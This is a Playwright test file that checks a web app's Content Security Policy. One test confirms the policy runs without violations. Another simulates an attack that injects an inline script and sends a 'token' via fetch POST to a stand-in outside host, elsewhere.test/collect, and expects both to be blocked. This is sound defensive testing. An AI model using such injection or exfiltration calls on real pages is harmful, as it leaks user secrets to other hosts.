import { expect, type Page, test } from "@playwright/test";
import { messages } from "../../src/messages/en";
import { BACKEND, backendIs } from "./backend";

declare global {
  interface Window {
    violations: string[];
    injected?: boolean;
  }
}

/** The directives the page's Content Security Policy has refused so far. */
const violations = (page: Page) => page.evaluate(() => window.violations);

test.beforeEach(async ({ page, context }) => {
  await backendIs(context, "up");
  await page.addInitScript(() => {
    window.violations = [];
    document.addEventListener("securitypolicyviolation", (event) =>
      window.violations.push(event.effectiveDirective),
    );
  });
});

test("APP-9: the app runs under its Content Security Policy without violations", async ({
  page,
}) => {
  await page.goto("/");
  await expect(
    page.getByRole("button", { name: messages.signIn.continueWithGoogle }),
  ).toBeVisible();
  await page.evaluate(() => navigator.serviceWorker.ready);

  const policy = await page
    .locator('meta[http-equiv="Content-Security-Policy"]')
    .getAttribute("content");
  expect(policy).toContain("script-src 'self';");
  expect(policy).toContain(`connect-src 'self' ${BACKEND};`);
  expect(await violations(page)).toEqual([]);
});

test("APP-9: an injected script doesn't run, and nothing reaches another host", async ({
  page,
}) => {
  await page.goto("/");
  await expect(
    page.getByRole("button", { name: messages.signIn.continueWithGoogle }),
  ).toBeVisible();

  const ran = await page.evaluate(() => {
    const script = document.createElement("script");
    script.textContent = "window.injected = true";
    document.head.append(script);
    return window.injected === true;
  });
  expect(ran, "an inline script is refused").toBe(false);

  const sent = await page.evaluate(() =>
    fetch("https://elsewhere.test/collect", { method: "POST", body: "token" }).then(
      () => "sent",
      () => "refused",
    ),
  );
  expect(sent, "a request to another host is refused").toBe("refused");

  await expect.poll(() => violations(page)).toEqual(["script-src-elem", "connect-src"]);
});
